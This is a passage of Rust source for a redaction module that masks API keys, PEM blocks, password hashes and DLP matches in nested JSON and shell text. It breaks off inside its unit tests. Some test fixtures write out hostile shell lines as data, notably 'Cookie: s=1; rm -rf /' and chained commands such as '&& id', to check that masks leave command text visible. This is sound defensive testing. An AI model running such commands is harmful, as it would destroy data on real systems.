        while hi - lo >= 2 && sub_matches(lo, hi - 1) {
            let tail_slice = &joined[overlapping[hi - 1].0.max(ms)..overlapping[hi - 1].1.min(me)];
            if is_cross_element_token_continuation(tail_slice) {
                break;
            }
            hi -= 1;
        }
        while hi - lo >= 2 && sub_matches(lo + 1, hi) {
            let head_slice = &joined[overlapping[lo].0.max(ms)..overlapping[lo].1.min(me)];
            if is_cross_element_token_continuation(head_slice) {
                break;
            }
            lo += 1;
        }
    }
    if hi - lo < 2 {
        return;
    }
    for &(cs, ce, addr, raw) in &overlapping[lo..hi] {
        let sub_s = ms.max(cs) - cs;
        let sub_e = me.min(ce) - cs;
        let view = strip_obfuscation_view(raw);
        let (orig_s, orig_e) = view.orig_span(sub_s, sub_e);
        if orig_s < orig_e {
            result.entry(addr).or_default().push((orig_s, orig_e));
        }
    }
}

/// Collect exact byte spans of canonical tokens, password hashes, PEM blocks,
/// and DLP matches spanning >= 2 string leaves anywhere in a nested JSON tree
/// (`depth <= 64`, `leaves <= 512`). Depth excess preserves exact partial spans
/// and whole-masks collected shallow leaves because their joined view is
/// incomplete; the existing redaction walk masks the over-depth subtree. Leaf
/// excess is different: a partial leaf set cannot prove the cross-leaf scan
/// complete, so callers must mask the whole value rather than treat it as clean.
fn collect_nested_leaf_splits(
    root: &Value,
    context: &RedactionContext,
    dlp: Option<(&crate::dlp::DlpEngine, bool)>,
    bounds: &mut NestedSplitBounds,
) -> std::collections::HashMap<usize, Vec<(usize, usize)>> {
    let mut result: std::collections::HashMap<usize, Vec<(usize, usize)>> =
        std::collections::HashMap::new();
    let mut leaves = Vec::new();
    collect_json_string_leaves(root, context, 0, &mut leaves, bounds);
    if bounds.depth_exceeded && !bounds.leaves_exceeded {
        // The joined shallow view is incomplete once a deep branch is omitted.
        // Whole-mask every collected shallow leaf in original coordinates; the
        // existing walk masks omitted deep subtrees. Continue scanning below so
        // matches and audit are preserved, and let span union merge overlaps.
        for &(addr, raw) in &leaves {
            result.entry(addr).or_default().push((0, raw.len()));
        }
    }
    if bounds.leaves_exceeded || leaves.len() < 2 {
        return result;
    }
    let mut joined = String::new();
    let mut ranges: Vec<(usize, usize, usize, &str)> = Vec::with_capacity(leaves.len());
    for (addr, raw) in leaves {
        let view = strip_obfuscation_view(raw);
        let cs = joined.len();
        joined.push_str(view.as_str());
        let ce = joined.len();
        if cs < ce {
            ranges.push((cs, ce, addr, raw));
        }
    }
    if ranges.len() < 2 || joined.is_empty() {
        return result;
    }
    let leaf_starts: std::collections::HashSet<usize> =
        ranges.iter().map(|&(cs, _, _, _)| cs).collect();
    let joined_bytes = joined.as_bytes();
    let boundary_ok = |start: usize| {
        start == 0
            || !joined_bytes[start - 1].is_ascii_alphanumeric() && joined_bytes[start - 1] != b'_'
            || leaf_starts.contains(&start)
    };

    if has_obfuscation_chars(&joined)
        || has_confusable_chars(&joined)
        || FAST_CONTENT_PRECHECK.is_match(&joined)
    {
        for (s, e) in crate::private_key_block::find_pem_spans(&joined) {
            mark_nested_match(&joined, &ranges, &mut result, s, e, None);
        }
        for m in crate::secret_corpus::PASSWORD_HASH_RE.find_iter(&joined) {
            if boundary_ok(m.start()) {
                mark_nested_match(
                    &joined,
                    &ranges,
                    &mut result,
                    m.start(),
                    m.end(),
                    Some(&|sub| crate::secret_corpus::PASSWORD_HASH_RE.is_match(sub)),
                );
            }
        }
        for &(name, ref regex) in CANONICAL_TOKEN_RULES_COMPILED.iter() {
            for caps in regex.captures_iter(&joined) {
                let Some(whole) = caps.get(0) else { continue };
                let prefix_len = caps.get(1).map_or(0, |m| m.len());
                let ts = whole.start() + prefix_len;
                let te = whole.end();
                if ts >= te || !boundary_ok(ts) {
                    continue;
                }
                let tok = &joined[ts..te];
                if !is_plausible_cross_break_sk(name, tok) {
                    continue;
                }
                mark_nested_match(
                    &joined,
                    &ranges,
                    &mut result,
                    ts,
                    te,
                    Some(&|sub| {
                        regex.captures(sub).is_some_and(|c| {
                            let Some(w) = c.get(0) else { return false };
                            let pl = c.get(1).map_or(0, |m| m.len());
                            let s = w.start() + pl;
                            let e = w.end();
                            s < e
                                && (name != "openai_api_key"
                                    || crate::secret_corpus::is_plausible_sk_token(&sub[s..e]))
                        })
                    }),
                );
            }
        }
    }
    if let Some((engine, include_pii)) = dlp {
        let (matches, _, bounds_spans) = engine.scan_bounded_with_spans(&joined);
        for m in matches {
            if matches!(m.category, crate::dlp::DlpCategory::Secret)
                || (include_pii && matches!(m.category, crate::dlp::DlpCategory::Pii))
            {
                mark_nested_match(
                    &joined,
                    &ranges,
                    &mut result,
                    m.start,
                    m.end,
                    Some(&|sub| {
                        let (sub_matches, sub_bounds_exceeded) = engine.scan_bounded(sub);
                        sub_bounds_exceeded
                            || sub_matches.iter().any(|sm| {
                                matches!(sm.category, crate::dlp::DlpCategory::Secret)
                                    || (include_pii
                                        && matches!(sm.category, crate::dlp::DlpCategory::Pii))
                            })
                    }),
                );
            }
        }
        for (start, end) in bounds_spans {
            mark_nested_match(&joined, &ranges, &mut result, start, end, None);
        }
    }
    result
}

/// Single bottom-up JSON AST pass for embedded JSON strings (BUG-014-14:
/// eliminates the quadratic 3-pass re-parsing cliff while keeping fixed-point
/// idempotence and `\u00xx` decoding).
fn redact_value_with(
    value: &Value,
    context: &RedactionContext,
    depth: usize,
    embedded_depth: usize,
    overlay: bool,
    dlp: Option<(&crate::dlp::DlpEngine, bool)>,
) -> Value {
    let mut bounds = NestedSplitBounds::default();
    let nested_spans = collect_nested_leaf_splits(value, context, dlp, &mut bounds);
    if bounds.requires_whole_value_mask() {
        return Value::String(MASK.into());
    }
    redact_node(
        value,
        context,
        depth,
        embedded_depth,
        overlay,
        dlp,
        None,
        &nested_spans,
    )
}

/// Value-kind-aware redaction for an exact `tokens` key (R12-B-2): preserve
/// numeric/bool/null telemetry (`{"tokens": 42}`, `{"tokens": [10, 20]}`,
/// `{"tokens": {"prompt": 10}}`) while masking non-empty string secret values
/// inside strings, arrays, or maps (`{"tokens": ["opensesame123"]}`).
fn redact_tokens_value(
    value: &Value,
    context: &RedactionContext,
    dlp: Option<(&crate::dlp::DlpEngine, bool)>,
    depth: usize,
) -> Value {
    if depth > 64 {
        return Value::String(MASK.into());
    }
    match value {
        Value::String(s) => {
            if s.is_empty() || crate::secret_corpus::is_redaction_marker(s) {
                value.clone()
            } else {
                Value::String(MASK.into())
            }
        }
        Value::Array(items) => Value::Array(
            items
                .iter()
                .map(|item| redact_tokens_value(item, context, dlp, depth + 1))
                .collect(),
        ),
        Value::Object(map) => Value::Object(
            map.iter()
                .map(|(k, v)| {
                    let rewritten_key = redact_text_with_context(k, context, dlp);
                    (
                        rewritten_key,
                        redact_tokens_value(v, context, dlp, depth + 1),
                    )
                })
                .collect(),
        ),
        Value::Number(_) | Value::Bool(_) | Value::Null => value.clone(),
    }
}

/// Whether `map` represents a generic JSON k/v pair object whose name key
/// (`"k"`, `"key"`, `"name"`, `"field"`) holds a sensitive key name (X15).
fn object_has_sensitive_kv_pair(
    map: &serde_json::Map<String, Value>,
    context: &RedactionContext,
) -> bool {
    let mut has_value_key = false;
    let mut sensitive_name = false;
    for (k, v) in map {
        if is_generic_kv_value_key(k) {
            has_value_key = true;
        }
        if is_generic_kv_name_key(k)
            && let Some(held) = v.as_str()
            && is_sensitive_kv_held_key(held, context, Operators::Mask)
        {
            sensitive_name = true;
        }
        if has_value_key && sensitive_name {
            return true;
        }
    }
    false
}

#[allow(clippy::too_many_arguments)]
fn redact_node(
    value: &Value,
    context: &RedactionContext,
    depth: usize,
    embedded_depth: usize,
    overlay: bool,
    dlp: Option<(&crate::dlp::DlpEngine, bool)>,
    fields: Option<&FieldDecisions>,
    nested_spans: &std::collections::HashMap<usize, Vec<(usize, usize)>>,
) -> Value {
    if depth > 64 || embedded_depth > 16 {
        return Value::String(MASK.into());
    }
    match value {
        Value::Object(map) => {
            let kv_pair_sensitive = object_has_sensitive_kv_pair(map, context);
            Value::Object(
                map.iter()
                    .map(|(key, value)| {
                        // Object keys can themselves contain copied credentials. Classify both the stored key and
                        // its rewritten form, and apply R3-names `quoted_fields::masks_field` so parsed JSON
                        // and text paths classify field names identically.
                        let kind = quoted_fields::ValueKind::of(value);
                        let cache =
                            fields.filter(|_| dlp.is_none() && key.len() <= MAX_BATCH_NAME_BYTES);
                        let cached = cache.and_then(|table| table.borrow().get(key).copied());
                        let (rewritten, sensitive) = if let Some((prior, mask)) = cached
                            && prior == kind
                        {
                            (key.clone(), mask)
                        } else {
                            let rewritten = redact_text_with_context(key, context, dlp);
                            let folded_key = fold_confusables_str(key);
                            let stripped_key = strip_obfuscation_and_fold_view(key);
                            let mask = quoted_fields::masks_field(key, kind, context)
                                || (folded_key.as_ref() != key.as_str()
                                    && quoted_fields::masks_field(
                                        folded_key.as_ref(),
                                        kind,
                                        context,
                                    ))
                                || (stripped_key.is_modified()
                                    && quoted_fields::masks_field(
                                        stripped_key.as_str(),
                                        kind,
                                        context,
                                    ))
                                || (key != &rewritten
                                    && quoted_fields::masks_field(&rewritten, kind, context));
                            if let Some(table) = cache
                                && key == &rewritten
                                && table.borrow().len() < MAX_BATCH_FIELDS
                            {
                                table.borrow_mut().insert(key.clone(), (kind, mask));
                            }
                            (rewritten, mask)
                        };
                        let value =
                            if sensitive || (kv_pair_sensitive && is_generic_kv_value_key(key)) {
                                Value::String(MASK.into())
                            } else if crate::secret_corpus::normalized_key(key) == "tokens"
                                && matches!(
                                    kind,
                                    quoted_fields::ValueKind::Text
                                        | quoted_fields::ValueKind::Container
                                )
                            {
                                redact_tokens_value(value, context, dlp, depth + 1)
                            } else {
                                redact_node(
                                    value,
                                    context,
                                    depth + 1,
                                    embedded_depth,
                                    overlay,
                                    dlp,
                                    fields,
                                    nested_spans,
                                )
                            };
                        (rewritten, value)
                    })
                    .collect(),
            )
        }
        Value::Array(values) => Value::Array(redact_array_elements(
            values,
            context,
            depth,
            embedded_depth,
            overlay,
            dlp,
            fields,
            nested_spans,
        )),
        Value::String(text) => {
            let pre_masked: Cow<'_, str> =
                if let Some(spans) = nested_spans.get(&std::ptr::from_ref(value).addr()) {
                    let mut sorted = spans.clone();
                    sorted.sort_unstable();
                    Cow::Owned(replace_sorted_spans(text, sorted, MASK))
                } else {
                    Cow::Borrowed(text.as_str())
                };
            let trimmed = pre_masked.trim();
            if trimmed.starts_with('{') || trimmed.starts_with('[') || trimmed.starts_with('"') {
                match crate::scan_view::parse_json_no_duplicates_with_depth(
                    trimmed,
                    crate::scan_view::MAX_EMBEDDED_JSON_PARSE_DEPTH,
                ) {
                    Ok(parsed) => {
                        #[cfg(test)]
                        EMBEDDED_JSON_STEPS.with(|count| count.set(count.get() + 1));
                        let mut inner_bounds = NestedSplitBounds::default();
                        let inner_nested =
                            collect_nested_leaf_splits(&parsed, context, dlp, &mut inner_bounds);
                        if inner_bounds.requires_whole_value_mask() {
                            return Value::String(MASK.into());
                        }
                        let projected = redact_node(
                            &parsed,
                            context,
                            depth + 1,
                            embedded_depth + 1,
                            overlay,
                            dlp,
                            fields,
                            &inner_nested,
                        );
                        let candidate = if projected != parsed {
                            serde_json::to_string(&projected).unwrap_or_else(|_| MASK.into())
                        } else {
                            pre_masked.into_owned()
                        };
                        // Single linear check (no re-parsing!) so raw escape artifacts
                        // (`\tenant=acme`) and line-wide rules (`Cookie:`) reach a
                        // fixed point in one pass while preserving valid masked JSON
                        // whenever `normalize_mask` matches.
                        let raw = redact_text_with_context(&candidate, context, dlp);
                        if normalize_mask(&raw) == normalize_mask(&candidate) {
                            return Value::String(candidate);
                        }
                        return Value::String(raw);
                    }
                    Err(crate::scan_view::JsonParseError::BoundsExceeded) => {
                        return Value::String(MASK.into());
                    }
                    Err(
                        crate::scan_view::JsonParseError::DuplicateKey
                        | crate::scan_view::JsonParseError::Invalid,
                    ) => {}
                }
            }
            let out = redact_text_with_context(&pre_masked, context, dlp);
            if overlay {
                return Value::String(overlay_with_context(&out, context, out.len(), false));
            }
            Value::String(out)
        }
        _ => value.clone(),
    }
}

/// Redact JSON arrays while also catching:
/// 1. Split PEM private-key blocks spanning multiple array elements (replacing
///    ALL elements from BEGIN through END, not just the first).
/// 2. Split canonical tokens, password hashes, structural PEM blocks, and DLP
///    matches spanning multiple string elements across interposed non-string
///    scalars (`number`/`null`/`bool`).
#[allow(clippy::too_many_arguments)]
fn redact_array_elements(
    values: &[Value],
    context: &RedactionContext,
    depth: usize,
    embedded_depth: usize,
    overlay: bool,
    dlp: Option<(&crate::dlp::DlpEngine, bool)>,
    fields: Option<&FieldDecisions>,
    nested_spans: &std::collections::HashMap<usize, Vec<(usize, usize)>>,
) -> Vec<Value> {
    let mut force_mask = vec![false; values.len()];
    if values.len() >= 2 {
        // 1. Split PEM blocks across array elements (stripping ANSI/OSC/BS/\0/ZW first),
        // covering both bare string arrays and content-block object arrays (b06_split_pem).
        const BLOCK_TEXT_KEYS: [&str; 6] =
            ["text", "content", "output", "stdout", "stderr", "value"];
        let extract_block_text = |v: &Value| -> Option<(String, Option<&'static str>)> {
            if let Some(s) = v.as_str() {
                return Some((strip_obfuscation_view(s).as_str().to_owned(), None));
            }
            if let Some(obj) = v.as_object() {
                for key in BLOCK_TEXT_KEYS {
                    if let Some(s) = obj.get(key).and_then(Value::as_str) {
                        return Some((strip_obfuscation_view(s).as_str().to_owned(), Some(key)));
                    }
                }
            }
            None
        };
        let extracted: Vec<Option<(String, Option<&'static str>)>> =
            values.iter().map(extract_block_text).collect();
        let pem_refs: Vec<Option<&str>> = extracted
            .iter()
            .map(|e| e.as_ref().map(|(s, _)| s.as_str()))
            .collect();
        for idx in crate::private_key_block::pem_array_element_indices(&pem_refs) {
            if idx < force_mask.len() {
                force_mask[idx] = true;
            }
        }
        // 2. Contiguous string/scalar runs (skipping interposed number/null/bool).
        let mut run_start = 0usize;
        while run_start < values.len() {
            if matches!(values[run_start], Value::Object(_) | Value::Array(_)) {
                run_start += 1;
                continue;
            }
            let mut run_end = run_start;
            let mut joined = String::new();
            let mut elem_spans: Vec<(usize, usize, usize)> = Vec::new();
            while run_end < values.len()
                && !matches!(values[run_end], Value::Object(_) | Value::Array(_))
            {
                if let Some(s) = values[run_end].as_str() {
                    let s_start = joined.len();
                    joined.push_str(s);
                    let s_end = joined.len();
                    if s_start < s_end {
                        elem_spans.push((s_start, s_end, run_end));
                    }
                }
                run_end += 1;
            }
            if elem_spans.len() >= 2 && !joined.is_empty() {
                type SubMatchFn<'a> = dyn Fn(&str) -> bool + 'a;
                type CrossMarkFn<'a> = dyn FnMut(usize, usize, Option<&SubMatchFn<'_>>) + 'a;
                // `matches_sub == None` marks every overlapping element (used
                // for split PEM). `Some(...)` trims leading/trailing elements
                // only when they do not continue a token (e.g. `"safe"`), so
                // `["first17", 123, null, "last18"]` never drops `"last18"`
                // while `["sk-", 1, null, "proj-...", "safe"]` keeps `"safe"`.
                let mut mark_cross_element =
                    |ms: usize, me: usize, matches_sub: Option<&SubMatchFn<'_>>| {
                        if ms >= me {
                            return;
                        }
                        let overlapping: Vec<(usize, usize, usize)> = elem_spans
                            .iter()
                            .copied()
                            .filter(|&(es, ee, _)| es < me && ee > ms)
                            .collect();
                        if overlapping.len() < 2 {
                            return;
                        }
                        let mut lo = 0usize;
                        let mut hi = overlapping.len();
                        if let Some(matches_sub) = matches_sub {
                            let sub_matches = |lo: usize, hi: usize| -> bool {
                                let s = ms.max(overlapping[lo].0);
                                let e = me.min(overlapping[hi - 1].1);
                                if s >= e
                                    || !joined.is_char_boundary(s)
                                    || !joined.is_char_boundary(e)
                                {
                                    return false;
                                }
                                let slice = &joined[s..e];
                                if matches_sub(slice) {
                                    return true;
                                }
                                let stripped = strip_obfuscation_view(slice);
                                if stripped.is_modified() && matches_sub(stripped.as_str()) {
                                    return true;
                                }
                                if slice.contains('\x08') {
                                    let bs = backspace_resolved_view(slice);
                                    if bs.is_modified() && matches_sub(bs.as_str()) {
                                        return true;
                                    }
                                }
                                false
                            };
                            while hi - lo >= 2 && sub_matches(lo, hi - 1) {
                                let tail_slice = &joined
                                    [overlapping[hi - 1].0.max(ms)..overlapping[hi - 1].1.min(me)];
                                if is_cross_element_token_continuation(tail_slice) {
                                    break;
                                }
                                hi -= 1;
                            }
                            while hi - lo >= 2 && sub_matches(lo + 1, hi) {
                                let head_slice =
                                    &joined[overlapping[lo].0.max(ms)..overlapping[lo].1.min(me)];
                                if is_cross_element_token_continuation(head_slice) {
                                    break;
                                }
                                lo += 1;
                            }
                        }
                        if hi - lo >= 2 {
                            for &(_, _, idx) in &overlapping[lo..hi] {
                                force_mask[idx] = true;
                            }
                        }
                    };
                let scan_joined = |haystack: &str,
                                   map_span: &dyn Fn(usize, usize) -> (usize, usize),
                                   mark: &mut CrossMarkFn<'_>| {
                    for (s, e) in crate::private_key_block::find_pem_spans(haystack) {
                        let (os, oe) = map_span(s, e);
                        mark(os, oe, None);
                    }
                    for m in crate::secret_corpus::PASSWORD_HASH_RE.find_iter(haystack) {
                        let (os, oe) = map_span(m.start(), m.end());
                        mark(
                            os,
                            oe,
                            Some(&|sub| crate::secret_corpus::PASSWORD_HASH_RE.is_match(sub)),
                        );
                    }
                    for &(name, ref regex) in CANONICAL_TOKEN_RULES_COMPILED.iter() {
                        for caps in regex.captures_iter(haystack) {
                            let Some(whole) = caps.get(0) else { continue };
                            let prefix_len = caps.get(1).map_or(0, |m| m.len());
                            let ts = whole.start() + prefix_len;
                            let te = whole.end();
                            if ts >= te {
                                continue;
                            }
                            if name == "openai_api_key"
                                && !crate::secret_corpus::is_plausible_sk_token(&haystack[ts..te])
                            {
                                continue;
                            }
                            let (os, oe) = map_span(ts, te);
                            mark(
                                os,
                                oe,
                                Some(&|sub| {
                                    regex.captures(sub).is_some_and(|c| {
                                        let Some(w) = c.get(0) else { return false };
                                        let pl = c.get(1).map_or(0, |m| m.len());
                                        let s = w.start() + pl;
                                        let e = w.end();
                                        s < e
                                            && (name != "openai_api_key"
                                                || crate::secret_corpus::is_plausible_sk_token(
                                                    &sub[s..e],
                                                ))
                                    })
                                }),
                            );
                        }
                    }
                    if let Some((engine, include_pii)) = dlp {
                        let (matches, _, bounds_spans) = engine.scan_bounded_with_spans(haystack);
                        for m in matches {
                            if matches!(m.category, crate::dlp::DlpCategory::Secret)
                                || (include_pii
                                    && matches!(m.category, crate::dlp::DlpCategory::Pii))
                            {
                                let (os, oe) = map_span(m.start, m.end);
                                mark(
                                    os,
                                    oe,
                                    Some(&|sub| {
                                        let (sub_matches, sub_bounds_exceeded) =
                                            engine.scan_bounded(sub);
                                        sub_bounds_exceeded
                                            || sub_matches.iter().any(|sm| {
                                                matches!(
                                                    sm.category,
                                                    crate::dlp::DlpCategory::Secret
                                                ) || (include_pii
                                                    && matches!(
                                                        sm.category,
                                                        crate::dlp::DlpCategory::Pii
                                                    ))
                                            })
                                    }),
                                );
                            }
                        }
                        for (start, end) in bounds_spans {
                            let (os, oe) = map_span(start, end);
                            mark(os, oe, None);
                        }
                    }
                };
                scan_joined(&joined, &|s, e| (s, e), &mut mark_cross_element);
                let strip_view = strip_obfuscation_view(&joined);
                if strip_view.is_modified() {
                    scan_joined(
                        strip_view.as_str(),
                        &|s, e| strip_view.orig_span(s, e),
                        &mut mark_cross_element,
                    );
                }
                if joined.contains('\x08') {
                    let bs_view = backspace_resolved_view(&joined);
                    if bs_view.is_modified() {
                        scan_joined(
                            bs_view.as_str(),
                            &|s, e| bs_view.orig_span(s, e),
                            &mut mark_cross_element,
                        );
                    }
                }
            }
            run_start = run_end;
        }
    }
    values
        .iter()
        .enumerate()
        .map(|(idx, value)| {
            if force_mask[idx] {
                if let Some(obj) = value.as_object() {
                    const BLOCK_TEXT_KEYS: [&str; 6] =
                        ["text", "content", "output", "stdout", "stderr", "value"];
                    let mut masked = obj.clone();
                    for key in BLOCK_TEXT_KEYS {
                        if masked.get(key).is_some_and(Value::is_string) {
                            masked.insert(key.into(), Value::String(MASK.into()));
                            break;
                        }
                    }
                    Value::Object(masked)
                } else {
                    Value::String(MASK.into())
                }
            } else {
                redact_node(
                    value,
                    context,
                    depth + 1,
                    embedded_depth,
                    overlay,
                    dlp,
                    fields,
                    nested_spans,
                )
            }
        })
        .collect()
}

/// Fields under a quoted name at any escape depth (R3-names): the one predicate the
/// redaction paths use, and the scanner the judge's masks read the escaped form with.
#[path = "redaction_quoted_fields.rs"]
pub mod quoted_fields;

#[cfg(test)]
#[path = "redaction_equivalence_tests.rs"]
mod equivalence_tests;

#[cfg(test)]
#[path = "redaction_incident_3983_tests.rs"]
mod incident_3983_tests;

#[cfg(test)]
#[path = "redaction_nested_overlay_tests.rs"]
mod nested_overlay_tests;

/// Synthetic test data with an explicit example label and a fixed-width case
/// number. No credential is read or needed to exercise the format matchers.
#[cfg(test)]
pub(crate) fn example_cloud_id(kind: &str, case: u16) -> String {
    assert!(matches!(kind, "AKIA" | "ASIA"));
    let value = format!("{kind}EXAMPLE{case:09}");
    assert_eq!(value.len(), 20);
    value
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn seeded_batch_redaction_matches_independent_rows_for_every_value_kind() {
        let seed = 0xcafe_1122u64;
        let mut rng = seed;
        for keys in [vec![], vec!["custom_value".to_owned()], vec![String::new()]] {
            let batch = JsonBatchRedactor::new(&keys);
            for case in 0..96 {
                rng = rng.wrapping_mul(6364136223846793005).wrapping_add(1);
                let value = match rng % 4 {
                    0 => serde_json::json!(["text", {"password": "inert-marker"}]),
                    1 => serde_json::json!(case),
                    2 => serde_json::json!({"custom_value":"nested", "plain":"label"}),
                    _ => serde_json::json!("text"),
                };
                let record = serde_json::json!({
                    "api_key": "inert-marker",
                    "custom_value": value,
                    "nested": {"token": value, "secret_reference": value},
                    "embedded": serde_json::json!({"password":"inert-marker"}).to_string(),
                    "copied password=fictional": "retained value",
                    "sample": format!("entry {case}"),
                });
                let result = batch.redact(&record);
                assert_eq!(
                    result,
                    redact_json(&record, &keys),
                    "seed={seed:#x} case={case}"
                );
                assert!(!result.to_string().contains("inert-marker"));
            }
            let many = Value::Object(
                (0..MAX_BATCH_FIELDS * 2)
                    .map(|n| (format!("field_{n}"), Value::Null))
                    .collect(),
            );
            assert_eq!(batch.redact(&many), redact_json(&many, &keys));
            assert!(batch.fields.borrow().len() <= MAX_BATCH_FIELDS);
        }
    }

    /// Wren #15700, Vellum #15701: on a file's contents a mask never takes a
    /// shell operator; elsewhere every mask stays.
    #[test]
    fn a_file_mask_never_takes_a_shell_operator() {
        let keys = vec!["db_pass".to_string()];
        for (line, conversation) in [
            (
                "echo \"password=\" > \"/x/y\"",
                "echo \"password=<redacted>/x/y\"",
            ),
            ("echo \"token=\" |\"x\"", "echo \"token=<redacted>x\""),
            // A configured name's field rule.
            ("echo \"db_pass=\" ;\"x\"", "echo \"db_pass=<redacted>x\""),
            // Vellum #15706: a quoted value holding only whitespace is no
            // value, so two strings never join.
            (
                "grep \"token=\" \"$file\"",
                "grep \"token=<redacted>$file\"",
            ),
            (
                "grep \"db_pass=\" \"$file\"",
                "grep \"db_pass=<redacted>$file\"",
            ),
            // Wren #15754: a span starting at a closing quote is command
            // text; split, it would hide `tee -a` behind the pipe.
            (
                "echo \"password=\" | tee -a \"$F\"",
                "echo \"password=<redacted>$F\"",
            ),
            (
                "echo \"db_pass=\" | tee -a \"$F\"",
                "echo \"db_pass=<redacted>$F\"",
            ),
        ] {
            assert_eq!(redact_file_text_with_keys(line, &keys), line, "{line}");
            assert_eq!(redact_text_with_keys(line, &keys), conversation, "{line}");
        }
        // Vellum #15752: a value holding an operator keeps it, and each run
        // around it is masked; the value's quotes and a blank run stay, so a
        // value of operators alone is left as it is. The container masks (a
        // built-in name, and a configured one), the shared content rule and
        // the configured field rule.
        for (line, out) in [
            (
                "  \"api_keys\": [\"fixture|value\"],",
                "  \"api_keys\": [\"<redacted>|<redacted>\"],",
            ),
            (
                "  \"db_pass\": [\"fixture&value\"],",
                "  \"db_pass\": [\"<redacted>&<redacted>\"],",
            ),
            (
                "TOKEN=\"a;b|c\"",
                "TOKEN=\"<redacted>;<redacted>|<redacted>\"",
            ),
            ("password='x<y'", "password='<redacted><<redacted>'"),
            ("secret=\"a > b\"", "secret=\"<redacted> > <redacted>\""),
            ("token=\"a&&b\"", "token=\"<redacted>&&<redacted>\""),
            ("token=\";&|\"", "token=\";&|\""),
            ("db_pass=\"x&y\"", "db_pass=\"<redacted>&<redacted>\""),
            ("db_pass='x;y'", "db_pass='<redacted>;<redacted>'"),
            ("db_pass=\"<>\"", "db_pass=\"<>\""),
            // A rule with no field rule after it (the URL credential).
            (
                "git clone https://u:x;y@example.test/r",
                "git clone https://<redacted>;<redacted>@example.test/r",
            ),
            // Wren #15754: every run of a fresh value is masked whole, as a
            // number, a word or brackets alike, its inner spaces with it.
            ("API_KEY=\"12;34\"", "API_KEY=\"<redacted>;<redacted>\""),
            ("password=\"ab;cd\"", "password=\"<redacted>;<redacted>\""),
            ("password=\"a;)(\"", "password=\"<redacted>;<redacted>\""),
            (
                "password=\"one two; three four\"",
                "password=\"<redacted>; <redacted>\"",
            ),
        ] {
            assert_eq!(redact_file_text_with_keys(line, &keys), out, "{line}");
            let conversation = redact_text_with_keys(line, &keys);
            assert!(
                ![
                    "fixture", "value", "a;b", "x<y", "a > b", "a&&b", "x&y", "x;y"
                ]
                .iter()
                .any(|part| conversation.contains(part)),
                "{line} -> {conversation}"
            );
        }
        for (line, out) in [
            ("export TOKEN=\"fixture-v\";", "export TOKEN=<redacted>;"),
            ("password=fixture-v > f", "password=<redacted> > f"),
            ("db_pass='fixture-v' && id", "db_pass=<redacted> && id"),
            // Vellum #15803: a quoted header ends at its string's closing
            // quote, so what follows (a write target) stays; otherwise the
            // rest of the line. Each run between operators is masked, names
            // and bare tokens too.
            (
                "curl -H \"Cookie: s=fixture\" https://example.test > out.html",
                "curl -H \"Cookie: <redacted>\" https://example.test > out.html",
            ),
            (
                "curl -H 'Cookie: s=v' > out.txt",
                "curl -H 'Cookie: <redacted>' > out.txt",
            ),
            (
                "curl -H \"Cookie: tok123\" https://example.test",
                "curl -H \"Cookie: <redacted>\" https://example.test",
            ),
            (
                "Cookie: a=b; c=d | tee x",
                "Cookie: <redacted>; <redacted> | tee x",
            ),
            ("Cookie: s=1; rm -rf /", "Cookie: <redacted>; rm -rf /"),
            (
                "Cookie: sessionid=fixture; other=x",
                "Cookie: <redacted>; <redacted>",
            ),
            (
                "Set-Cookie: a=fixture|tee x",
                "Set-Cookie: <redacted>|tee x",
            ),
            (
                "Cookie: prefs=a,b,c; sid=fixture",
                "Cookie: <redacted>; <redacted>",
            ),
            // A second quoted header on the line is masked too.
            (
                "curl -H 'Cookie: a=v' -H 'Cookie: b=w' > out",
                "curl -H 'Cookie: <redacted>' -H 'Cookie: <redacted>' > out",
            ),
            // BUG-014-07: per-pair Cookie masking keeps target URLs and commands visible.
            (
                "\"cmd\": \"curl -H 'Cookie: s=v' https://example.test\\nid\"",
                "\"cmd\": \"curl -H 'Cookie: <redacted>' https://example.test\\nid\"",
            ),
            // BUG-014-07: shell variable splices (`$A`) stay visible while surrounding
            // cookie pairs are masked.
            (
                "curl -H \"Cookie: a=\"$A\"; sid=fixture\" -o out",
                "curl -H \"Cookie: <redacted>\"$A\"; <redacted>\" -o out",
            ),
            (
                "curl -H \"Cookie: a=\"$A\"; sid=fixture",
                "curl -H \"Cookie: <redacted>\"$A\"; <redacted>",
            ),
            // Wren #15815: an earlier rule's mask inside the word (a token)
            // does not end it.
            (
                "curl -H \"Cookie: a=\"eyJabcdefghij.klm.nop\"; sid=fixture\" -o out",
                "curl -H \"Cookie: <redacted>\"<redacted>\"; <redacted>\" -o out",
            ),
            (
                "curl -H 'Cookie: s=v'>out.txt",
                "curl -H 'Cookie: <redacted>'>out.txt",
            ),
            (
                "curl -H \"Cookie: s=fixture; other=x\" -o out",
                "curl -H \"Cookie: <redacted>; <redacted>\" -o out",
            ),
            // BUG-014-07: method calls after the string stay visible.
            (
                "header(\"Cookie: s=v\").send() > out",
                "header(\"Cookie: <redacted>\").send() > out",
            ),
            // Stated limits (Wren #15804 (3), #15808, Vellum #15805): a
            // cookie continued in a later string of the same expression, or
            // given as a later word, is shown.
            (
                "\"Cookie: sid=\" + sid + \"; csrf=fixture\"",
                "\"Cookie: <redacted>\" + sid + \"; csrf=fixture\"",
            ),
            (
                "printf 'Cookie: sid=%s' fixture",
                "printf 'Cookie: <redacted>' fixture",
            ),
            // The code and pattern shapes the recount found (Rust fields, a
            // grep pattern), as they come out.
            ("    cookie: Cookie,", "    cookie: <redacted>"),
            (
                "grep -i '^Set-Cookie: sid' h.txt",
                "grep -i '^Set-Cookie: <redacted>' h.txt",
            ),
            // Stated exception to "no mask removes a quote it did not open"
            // (Vellum #15809), as on master: a value with no operator that
            // starts at a closing quote takes the next string's opening quote
            // too, two quotes, so the pairing after it holds.
            (
                "echo \"password=\" foo \"bar\"",
                "echo \"password=<redacted>bar\"",
            ),
            // A value ending in `=`, or a value's part before another rule's
            // mask, is masked.
            ("cookie: dGhpc2lzYWZpeHR1cmU=", "cookie: <redacted>"),
            (
                "cookie: x-eyJabcdefghij.klm.nop",
                "cookie: <redacted><redacted>",
            ),
        ] {
            assert_eq!(redact_file_text_with_keys(line, &keys), out, "{line}");
        }
        // Wren #15808: a second pass changes nothing on a quoted header's
        // word (no closing quote is lost, so no span runs on).
        for line in [
            "curl -H \"Cookie: a=\"$A\"; sid=fixture\" -o out",
            "curl -H \"Cookie: a=\"eyJabcdefghij.klm.nop\"; sid=fixture\" -o out",
            "header(\"Cookie: s=v\").send() > out",
            "X=$(curl -s -H \"Cookie: s=v\"); id",
